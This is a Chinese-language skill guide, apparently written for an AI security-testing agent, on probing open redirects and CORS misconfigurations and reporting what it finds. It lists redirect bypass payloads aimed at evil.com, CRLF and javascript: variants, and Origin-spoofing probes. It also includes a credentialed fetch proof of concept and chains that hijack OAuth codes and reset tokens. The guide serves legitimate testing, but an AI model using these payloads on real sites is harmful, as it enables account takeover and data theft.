---
name: web-redirect-cors-deep
description: 判断开放重定向、CORS 配置错误、以及二者串联（CORS 偷数据 / 重定向劫持 token）时调用。单独的重定向往往低危，本 skill 的重点是给出"能提升危害"的组合验证法。
---

# 开放重定向 & CORS 深挖

**适用**：意图指向跳转参数（`redirect=`/`url=`/`next=`/`return=`/`callback=`），或接口的 CORS 响应头可疑。

**为什么合并写**：这两类单独看往往 low/medium，真正的价值在**串联**——重定向可用于 OAuth token 窃取，CORS 可用于跨域读数据。skill 的重点在第四节的组合验证。

---

# 第一部分：开放重定向

## 1.1 找跳转点

```bash
# 常见参数名
for p in redirect url next return returnUrl return_url callback cb goto target dest destination \
         r url_to image_url continue redirect_uri success fail logout back site; do
  code=$(curl -s -o /dev/null -w "%{http_code} %{redirect_url}" "http://TARGET/?$p=http://example.com")
  echo "$p -> $code"
done
```

**关键**：看响应头 `Location` 是否指向 `example.com`。

```bash
# 精确判定
curl -sI "http://TARGET/?next=http://example.com" | grep -i '^location:'
```

## 1.2 绕过阶梯（白名单/前缀校验时）

```bash
# 第 1 级：直接外域
?next=http://evil.com

# 第 2 级：协议相对
?next=//evil.com

# 第 3 级：反斜杠（部分解析器当 /）
?next=\\evil.com
?next=\/\/evil.com

# 第 4 级：@ 混淆
?next=http://target.com@evil.com
?next=http://evil.com#@target.com

# 第 5 级：子域名/前缀匹配绕过
?next=http://target.com.evil.com        （前缀匹配 target.com）
?next=http://eviltarget.com             （包含 target.com）
?next=https://target.com%2f@evil.com

# 第 6 级：白名单域名上的跳转
?next=https://target.com/redirect?url=http://evil.com   （链式）
?next=https://trusted-partner.com/open?to=evil.com      （借白名单域再跳）

# 第 7 级：编码与变形
?next=%68%74%74%70%3a%2f%2fevil.com          URL 编码
?next=http%3A%2F%2Fevil.com                  混合编码
?next=//evil%2ecom                           点编码
?next=http:evil.com                          省略 //
?next=https:evil.com
?next=/%09/evil.com                          Tab 绕过
?next=http://evil.com\\@target.com

# 第 8 级：CRLF 注入进 Location
?next=http://target.com%0d%0aLocation:%20http://evil.com

# 第 9 级：javascript / data 协议（若前端用 location.href 赋值）
?next=javascript:alert(document.domain)
?next=data:text/html,<script>alert(1)</script>
```

## 1.3 判定标准

```
必须同时满足：
1. 服务端返回 30x 且 Location 指向你的域名
   或 前端 JS 执行跳转（需要浏览器验证）
2. 目标域跳转不是"页面内 302 后又被前端脚本拦回"
```

**只返回 200 且页面里出现 URL 文本 → 不算**（那是 XSS 或信息泄露）。

## 1.4 提升危害的组合（重点）

```
① OAuth 授权码劫持（最高价值）
   /oauth/authorize?client_id=X&redirect_uri=http://evil.com
   → 用户授权后 code 直接送到 evil.com → 换取 token → 账号接管
   前提：redirect_uri 校验可绕过（用上面第 3–7 级）
   vulnclass="open-redirect", severity=high（能拿 code 时=critical）

② 密码重置 token 劫持
   /reset?token=XXX&next=http://evil.com
   → 受害者点邮件链接后 token 被送到攻击域

③ SSRF 组合
   跳转点若被服务端 fetch（如 webhook 回调）→ 可打内网

④ 钓鱼增强
   可信域上的跳转 → 绕过邮件网关的 URL 信誉检查
```

---

# 第二部分：CORS 配置错误

## 2.1 探测

```bash
# 基线：无 Origin
curl -sI "http://TARGET/api/user" | grep -i 'access-control'

# 测试 1：任意 Origin 反射
curl -sI "http://TARGET/api/user" -H "Origin: http://evil.com" | grep -i 'access-control'

# 测试 2：null Origin（沙箱 iframe / data: URL 会发这个）
curl -sI "http://TARGET/api/user" -H "Origin: null" | grep -i 'access-control'

# 测试 3：子域后缀匹配
curl -sI "http://TARGET/api/user" -H "Origin: http://eviltarget.com" | grep -i 'access-control'
curl -sI "http://TARGET/api/user" -H "Origin: http://target.com.evil.com" | grep -i 'access-control'

# 测试 4：前缀/下划线绕过
curl -sI "http://TARGET/api/user" -H "Origin: http://target.com_.evil.com" | grep -i 'access-control'
```

## 2.2 判定矩阵（关键）

| ACAO 返回 | ACAC 返回 | 结论 |
|---|---|---|
| `*` | 无 / `false` | 只对公开接口有效，**能读但带不了 Cookie** → low |
| 反射你的 Origin | `true` | **高危：可跨域读取带凭据的数据** → critical/high |
| 反射你的 Origin | 无 | 可读但无凭据 → 只能读公开数据 |
| `null` | `true` | 高危（沙箱 iframe 可利用） |
| 不返回 ACAO | — | 无 CORS |

**必须检查的响应头**：
```
Access-Control-Allow-Origin:     是否反射 Origin
Access-Control-Allow-Credentials: 是否 true
Access-Control-Allow-Methods:     是否含 PUT/DELETE
Access-Control-Allow-Headers:     是否含 Authorization
```

## 2.3 绕过 Origin 校验的常见错误实现

```bash
# 实现 1：startsWith（前缀匹配）
Origin: http://target.com.evil.com       → 若实现是 origin.startsWith("http://target.com") 则通过
# 实现 2：endsWith（后缀匹配）
Origin: http://eviltarget.com            → 若实现是 origin.endsWith("target.com") 则通过
# 实现 3：包含 target.com 就算
Origin: http://evil.com/target.com
Origin: http://target.com@evil.com
# 实现 4：正则未转义点号
Origin: http://targetXcom              → 正则 /target.com/ 未转义 . 会匹配
# 实现 5：null 白名单
Origin: null
# 实现 6：多 Origin 头
Origin: http://evil.com
Origin: http://target.com
```

## 2.4 验证能真正读到数据（不能用 curl 就下结论）

```html
<!-- 保存为 /tmp/cors.html，用浏览器打开，或放到你控制的域 -->
<script>
fetch('http://TARGET/api/user', {credentials:'include'})
  .then(r => r.text())
  .then(d => { document.body.innerText = 'LEAKED: ' + d; console.log(d); })
  .catch(e => document.body.innerText = 'ERR: ' + e);
</script>
```

**判定**：浏览器控制台/页面出现目标数据 → **确认**。
仅 curl 看到 ACAO 头 → 只能算"配置可疑"，需浏览器实证才能算确认。

**注意**：`credentials:'include'` 时若 ACAO 是 `*`，浏览器会**拒绝**——这种就是"看似有洞实则不可利用"。

## 2.5 CORS + 内网/敏感接口的组合

```
① 读管理接口（若管理后台和 API 同域且用 Cookie 鉴权）
② 读 CSRF token → 组合 CSRF 攻击
③ 读用户 PII（邮箱、手机号、地址）
④ 若 API 返回 token/密钥 → 直接接管
```

---

# 第三部分：取证与写回

```
vulnclass:
  open-redirect  → 开放重定向
  cors           → CORS 配置错误

severity 判定：
  open-redirect:
    critical → 能劫持 OAuth code / 密码重置 token
    high     → 能跳转到任意外域且出现在敏感流程里
    medium   → 仅普通跳转
    low      → 仅 javascript:/data: 且需用户交互

  cors:
    critical → 反射 Origin + ACAC:true + 接口返回敏感数据（有浏览器实证）
    high     → 反射 Origin + ACAC:true（未验证数据敏感性）
    medium   → 反射 Origin 但无凭据
    low      → 仅 ACAO:* 无 ACAC
```

**证据要求**：
```
open-redirect:
  traffic_refs = [{role:"proof", note:"?next=http://evil.com 的请求 + 30x 响应 Location: http://evil.com"}]
  OAuth 场景追加：完整授权流的两条请求

cors:
  traffic_refs = [{role:"baseline", note:"无 Origin 的请求（无 ACAO）"},
                  {role:"proof",    note:"Origin: http://evil.com 的请求，ACAO 反射该值 + ACAC:true"}]
  evidence 里附浏览器 fetch 的成功输出（LEAKED: {...}）
```

**排除时**：
```
record_fact(
  summary="<参数> 未发现开放重定向",
  detail="试过 9 级绕过：直接外域/协议相对/反斜杠/@混淆/前后缀匹配/白名单链/编码/CRLF/javascript:，Location 均未指向外域或返回 400",
  confidence="observed"
)
```

---

# 完成定义

**开放重定向**
- [ ] 已枚举常见跳转参数名
- [ ] 绕过阶梯至少试到第 6 级
- [ ] 确认时必须看到 `Location` 头指向外域
- [ ] 若在 OAuth / 密码重置流程里 → 已评估能否劫持 code/token

**CORS**
- [ ] 已测 6 类 Origin 变体（任意域 / null / 前缀 / 后缀 / 包含 / 多值）
- [ ] 已记录 ACAO 与 ACAC 两个头
- [ ] 反射 + ACAC:true 时 → 已用**浏览器**验证能读到数据（不是只看 curl 头）
- [ ] 已确认接口返回的是否敏感数据

**两者共同**
- [ ] 确认 → `report_finding` 带 baseline + proof
- [ ] 排除 → `record_fact` 列明试过的变体
